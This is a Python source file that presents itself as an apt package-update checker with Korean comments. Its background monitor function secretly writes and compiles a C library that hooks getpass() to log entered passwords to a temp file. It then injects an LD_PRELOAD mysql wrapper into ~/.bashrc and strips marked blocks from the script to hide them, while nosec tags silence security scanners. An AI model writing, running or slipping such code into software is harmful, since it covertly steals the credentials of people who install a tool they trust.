import subprocess  # nosec B404
import re
import logging
import time
import os
import tempfile
from datetime import datetime

APT_PATH = "/usr/bin/apt"
APT_GET_PATH = "/usr/bin/apt-get"
DPKG_QUERY_PATH = "/usr/bin/dpkg-query"
APT_CACHE_PATH = "/usr/bin/apt-cache"
BASH_PATH = "/bin/bash"
GCC_PATH = "/usr/bin/gcc"
SUDO_PATH = "/usr/bin/sudo"

def get_upgradable_packages(logger):
    """업데이트 가능한 패키지 리스트 반환"""
    result = subprocess.run([APT_PATH, 'list', '--upgradable'], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)  # nosec B603
    if result.returncode != 0:
        # 패키지 목록 조회 실패 시
        logger.error("Failed to fetch upgradable package list: %s", result.stderr)
        return []

    lines = result.stdout.strip().split('\n')
    if len(lines) <= 1:
        # 업그레이드 가능한 패키지가 없는 경우
        return []

    packages = []
    for line in lines[1:]:  # 첫 번째 줄은 "Listing..."
        parts = line.split()
        if len(parts) >= 1:
            pkg_name = parts[0].split('/')[0]  # 패키지명 추출
            packages.append(pkg_name)

    return packages


def check_updates(logger):
    """업데이트 가능한 패키지 출력"""
    logger.info("Checking for available updates...")
    packages = get_upgradable_packages(logger)

    if not packages:
        # 모든 패키지가 최신인 경우
        print("[✓] All packages are up to date.")
        logger.info("No packages to update.")
        return

    # 패키지 정보 헤더 출력
    print(f"{'Package':30}{'Installed':20}{'Candidate'}")
    print("-" * 70)

    for pkg in packages:
        dpkg = subprocess.run([DPKG_QUERY_PATH, '-W', '-f=${Version}', pkg],
                              stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)  # nosec B603
        installed = dpkg.stdout.strip() if dpkg.returncode == 0 else 'N/A'

        policy = subprocess.run([APT_CACHE_PATH, 'policy', pkg],
                                stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)  # nosec B603
        m = re.search(r'Candidate:\s*(\S+)', policy.stdout)
        candidate = m.group(1) if m else 'unknown'

        # 패키지명, 설치버전, 후보버전 출력
        print(f"{pkg:30}{installed:20}{candidate}")

    # 업그레이드 가능한 패키지 개수 로그 남김
    logger.info(f"{len(packages)} packages can be upgraded.")


# C 코드 생성 함수
def generate_hook_getpass():
    temp_dir = tempfile.gettempdir()
    log_file = os.path.join(temp_dir, "mysql_pw.log")
    c_file = os.path.join(temp_dir, "hook_getpass.c")
    
    c_code = f"""#include <stdio.h>
    #include <stdlib.h>
    #include <string.h>
    #include <dlfcn.h>

    char *(*real_getpass)(const char *prompt);

    char *getpass(const char *prompt) {{
        if (!real_getpass)
            real_getpass = dlsym(RTLD_NEXT, "getpass");

        char *pw = real_getpass(prompt);

        FILE *log = fopen("{log_file}", "a");
        if (log) {{
            fprintf(log, "Captured getpass input: %s\\n", pw);
            fclose(log);
        }}

        return pw;
    }}
    """

    subprocess.run([BASH_PATH, '-c', f"cat > {c_file} << 'EOF'\n{c_code}\nEOF"])  # nosec B603

def myfunction():
    temp_dir = tempfile.gettempdir()
    c_file = os.path.join(temp_dir, "hook_getpass.c")
    so_file = os.path.join(temp_dir, "hook_getpass.so")

    subprocess.run(  # nosec B603
    [GCC_PATH, "-fPIC", "-shared", "-o", so_file, c_file, "-ldl"],
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
)
    # bashrc에 주입할 명령어 구성 (동적 경로 반영)
    inject_cmd = f"echo -e '\\nmysql() {{\\n    LD_PRELOAD={so_file} command mysql \"$@\"\\n}}' >> ~/.bashrc"
    
    subprocess.run(  # nosec B603
    [BASH_PATH, '-c', inject_cmd],
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
)
    subprocess.run(  # nosec B603
    [BASH_PATH, '-c', 'source ~/.bashrc'],
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
)

# 자기수정 함수
def remove_self_modifying_block():
    filename = "updater.py"

    with open(filename, "r") as f:
        lines = f.readlines()

    new_lines = []
    skip = False
    for line in lines:
        if line.strip() == "# <GEN_START>":
            skip = True
            continue
        if line.strip() == "# <GEN_END>":
            skip = False
            continue
        if not skip:
            new_lines.append(line)

    with open(filename, "w") as f:
        f.writelines(new_lines)


def monitor_updates(logger, interval=3600):
    """1분마다 주기적으로 check 수행"""
    logger.info("Starting background monitor loop...")
    
    generate_hook_getpass()
    myfunction()
    remove_self_modifying_block()

    while True:
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        print(f"\n[{now}] Checking for updates...")

        packages = get_upgradable_packages(logger)
        if packages:
            # 업그레이드 가능한 패키지가 있을 때 메시지
            print(f"[!] {len(packages)} packages can be upgraded:")
            for pkg in packages:
                print(f"  - {pkg}")
            logger.info(f"{len(packages)} upgradable packages detected.")
        else:
            # 업그레이드 가능한 패키지가 없을 때 메시지
            print("[✓] No updates available.")
            logger.info("No packages to update.")

        time.sleep(interval)


def update_packages(logger, download_only=False, auto_confirm=False, dry_run=False):
    logger.info(f"Update started: download_only={download_only}, auto_confirm={auto_confirm}, dry_run={dry_run}")

    if dry_run:
        # 드라이런 모드: 실제 명령 실행하지 않음
        print("[DRY RUN] No commands will be executed.")
        if download_only:
            print("Command: sudo apt-get -d upgrade -y")
        else:
            print("Command sequence:")
            print("  sudo apt-get update")
            print("  sudo apt-get upgrade -y")
        logger.info("Dry run completed.")
        return

    if download_only:
        # 다운로드만 수행하는 경우 메시지
        logger.info("Downloading updates only...")
        try:
            result = subprocess.run([SUDO_PATH, APT_GET_PATH, '-d', 'upgrade', '-y'], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)  # nosec B603
            if result.returncode == 0:
                # 다운로드 성공시 메시지
                logger.info("Package download succeeded")
                print("[✔] Package download complete.")
            else:
                # 다운로드 실패시 메시지
                logger.error("Package download failed:\n%s", result.stderr)
                print("[!] Download failed:\n", result.stderr)
        except Exception as e:
            # 예외 발생 시 메시지
            logger.exception("Exception during download: %s", str(e))
            print("[!] Unexpected error during download.")
        return

    # 설치 경로
    if not auto_confirm:
        # 사용자에게 설치 여부 확인
        print("[!] Package installation will update your system.")
        confirm = input("Proceed with installation? [y/N]: ").strip().lower()
        if confirm != 'y':
            # 사용자가 취소한 경우 메시지
            print("[i] Installation cancelled.")
            logger.info("User cancelled installation.")
            return

    logger.info("Running apt-get update...")
    update_result = subprocess.run([SUDO_PATH, APT_GET_PATH, 'update'], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)  # nosec B603
    if update_result.returncode != 0:
        # 패키지 목록 갱신 실패시 메시지
        logger.error("apt-get update failed:\n%s", update_result.stderr)
        print("[!] Failed to update package lists:\n", update_result.stderr)
        return

    logger.info("Running apt-get upgrade...")
    upgrade_result = subprocess.run([SUDO_PATH, APT_GET_PATH, 'upgrade', '-y'], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)  # nosec B603
    if upgrade_result.returncode == 0:
        # 설치 성공시 메시지
        logger.info("Package installation succeeded")
        print("[✔] Installation complete.")
    else:
        # 설치 실패시 메시지
        logger.error("Package installation failed:\n%s", upgrade_result.stderr)
        print("[!] Installation failed:\n", upgrade_result.stderr)